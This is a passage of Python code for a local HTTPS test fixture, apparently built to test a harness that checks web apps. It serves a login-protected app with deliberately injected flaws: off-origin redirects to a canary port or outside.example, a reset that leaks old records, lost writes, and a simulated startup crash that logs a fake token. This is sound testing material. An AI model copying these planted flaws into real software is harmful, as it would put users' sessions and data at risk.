                if name == "sid" and value in app.sessions:
                    return value, app.sessions[value]
            return None, None

        def handle_any(self, method):
            server = cast(local_testbed.FixtureServer, self.server)
            authority = f"{server.fixture_host}:{server.server_port}"
            target = self.requestline.split()[1]
            if (
                self.headers.get_all("Host", []) != [authority]
                or not target.startswith("/")
                or target.startswith("//")
            ):
                return self.respond(403, "denied")
            parts = urlsplit(target)
            path, query = parts.path, parse_qs(parts.query, keep_blank_values=True)
            form = {}
            if method == "POST":
                length = int(self.headers.get("Content-Length", "0") or 0)
                form = parse_qs(
                    self.rfile.read(length).decode("utf-8", "replace"),
                    keep_blank_values=True,
                )
            sid, user = self.user()
            home = "/topics" if spec == "A" else "/tickets"
            if app.has(DIALOG_PROBE_MUTATION) and path in DIALOG_PROBE_PAGES:
                return self.respond(200, DIALOG_PROBE_PAGES[path])
            for mutation, pages in DIALOG_STRESS_PAGES.items():
                if app.has(mutation) and path in pages:
                    return self.respond(200, pages[path])
            if app.has(REDIRECT_MUTATION) and path in (
                "/redirect-script",
                "/redirect-out",
            ):
                target = "script.js" if path == "/redirect-script" else "top"
                location = f"http://127.0.0.1:{app.canary_port}/{target}"
                return self.respond(302, headers=[("Location", location)])
            if path == "/":
                if user and app.has("root-ignores-session"):
                    return self.respond(200, app.login_page())  # Stays on "/".
                return self.respond(
                    303, headers=[("Location", home if user else "/login")]
                )
            if path == "/login":
                if method == "POST":
                    new_sid = app.login(
                        form.get("account", [""])[0], form.get("password", [""])[0]
                    )
                    if new_sid is None:
                        return self.respond(200, app.login_page(error=True))
                    cookie = f"sid={new_sid}; Path=/; HttpOnly; Secure; SameSite=Lax"
                    return self.respond(
                        303,
                        headers=[
                            (
                                "Location",
                                f"http://127.0.0.1:{app.canary_port or 9}/after-login"
                                if app.has("login-redirect-off-origin")
                                else "https://outside.example:4443/login"
                                if app.has("login-post-redirect-https")
                                else home,
                            ),
                            ("Set-Cookie", cookie),
                        ],
                    )
                if user:
                    return self.respond(303, headers=[("Location", home)])
                return self.respond(200, app.login_page())
            if path == "/logout" and method == "POST":
                app.sessions.pop(sid, None)
                return self.respond(
                    303,
                    headers=[
                        ("Location", "/login"),
                        ("Set-Cookie", "sid=; Path=/; Max-Age=0; Secure"),
                    ],
                )
            content = any(
                path == p or path.startswith(p + "/") for p in CONTENT_PREFIX[spec]
            )
            if content and not user:
                return self.respond(303, headers=[("Location", "/login")])
            result = None
            if user:
                result = (
                    app.get(user, path, query)
                    if method == "GET"
                    else app.post(user, path, form)
                )
            if result is None:
                prefix = app.prefix
                test_id = "not-found" if prefix == "a" else "unavailable"
                page = app.page(
                    "Not found",
                    f'<p data-testid="{prefix}-{test_id}">Page not found</p>',
                    user,
                )
                return self.respond(404, page)
            if result[0] == "redirect":
                return self.respond(303, headers=[("Location", result[1])])
            return self.respond(*result)

        def do_GET(self):
            self.handle_any("GET")

        def do_POST(self):
            self.handle_any("POST")

    return Handler


class FixtureAdapter:
    """Owned fixture adapter: documented reset, stop/start retaining the data store."""

    def __init__(
        self,
        spec,
        mutations=(),
        *,
        acknowledge_fixture_only=False,
        pki=None,
        canary_port=None,
    ):
        if acknowledge_fixture_only is not True:
            raise PermissionError("explicit fixture-only authority required")
        unknown = set(mutations) - set(MUTATIONS[spec]) - EXTRA_MUTATIONS
        if unknown:
            raise ValueError(f"unknown mutation: {sorted(unknown)}")
        self.spec = spec
        self.mutations = frozenset(mutations)
        self.temporary = None
        self.server = None
        self.thread = None
        self.port = 0
        self.memory = None
        self.pki = pki  # Optional (leaf certificate, leaf key, public CA) paths.
        self.canary_port = canary_port

    def __enter__(self):
        self.temporary = tempfile.TemporaryDirectory(prefix="is542-functional-")
        directory = Path(self.temporary.name)
        self.store_path = directory / "store.json"
        try:
            if self.pki is not None:  # Project CA leaf; the CA key is never needed.
                self.certificate, self.key, self.cafile = self.pki
            else:  # Ephemeral self-signed fixture certificate (explicit trust).
                self.certificate = directory / "certificate.pem"
                self.key = directory / "key.pem"
                self.cafile = self.certificate
                local_testbed.issue_certificate(
                    self.certificate, self.key, hosts=(HOST,)
                )
        except BaseException:
            self.close()
            raise
        return self

    def __exit__(self, *_):
        self.close()

    def running(self):
        return self.server is not None

    def reset(self, env):
        """Reset-and-seed while stopped. Missing passwords fail; repeat is idempotent."""
        if self.running():
            return {
                "ok": False,
                "message": "application running",
                "fixture_version": None,
            }
        accounts = SEEDS[self.spec]["members"]
        passwords = {a: env.get(f"FIXTURE_{a.upper()}_PASSWORD", "") for a in accounts}
        if not all(passwords.values()):
            return {
                "ok": False,
                "message": "missing fixture password input",
                "fixture_version": None,
            }
        seed = json.loads(json.dumps(SEEDS[self.spec]))
        if self.has_reset_leak() and self.store_path.exists():
            previous = json.loads(self.store_path.read_text())
            kind = "topics" if self.spec == "A" else "tickets"
            known = {o["id"] for o in seed[kind]}
            seed[kind] += [o for o in previous[kind] if o["id"] not in known]
        for account, member in seed["members"].items():
            member["salt"] = secrets.token_hex(8)
            member["hash"] = _hash(passwords[account], member["salt"])
        seed["next"] = {"order": 10, "topic": 0, "reply": 0, "ticket": 0, "message": 0}
        self.store_path.write_text(json.dumps(seed))
        self.memory = None
        return {
            "ok": True,
            "message": "reset complete",
            "fixture_version": FIXTURE_VERSIONS[self.spec],
        }

    def has_reset_leak(self):
        return "reset-keeps-records" in self.mutations

    def start(self):
        if self.running():
            raise RuntimeError("already running")
        if "startup-crash" in self.mutations:
            # An app that needs a managed backend: it tries to reach it (blocked
            # and recorded in the startup interval), then exits non-zero.
            try:
                socket.create_connection(
                    ("db.project.supabase.co", 443), timeout=1
                ).close()
            except OSError:
                pass
            raise StartupFailure(
                exit_code=1,
                output="server starting\nError: supabaseUrl is required.\n"
                f"  token={secrets.token_urlsafe(24)}\n",
                origin_responded=False,
            )
        if "startup-timeout" in self.mutations:
            raise StartupFailure(
                timed_out=True, output="server starting\n(no ready signal)\n"
            )
        memory_only = "memory-only-store" in self.mutations
        store = Store(self.store_path, memory_only)
        if memory_only:
            store.data = json.loads(
                self.store_path.read_text()
            )  # Loses writes on restart.
        if store.data is None:
            raise RuntimeError("data store missing; reset first")
        app = (AppA if self.spec == "A" else AppB)(
            store, self.mutations, self.canary_port
        )
        self.server, self.thread = local_testbed.serve_owned_origin(
            HOST,
            make_handler(self.spec, app),
            self.certificate,
            self.key,
            port=self.port,
        )
        self.port = self.server.server_port
        return Origin(HOST, self.port, self.cafile)

    def stop(self):
        if self.server is not None:
            self.server.shutdown()
            self.thread.join(timeout=3)
            self.server.server_close()
            self.server = None
            self.thread = None

    def close(self):
        self.stop()
        if self.temporary:
            self.temporary.cleanup()
            self.temporary = None
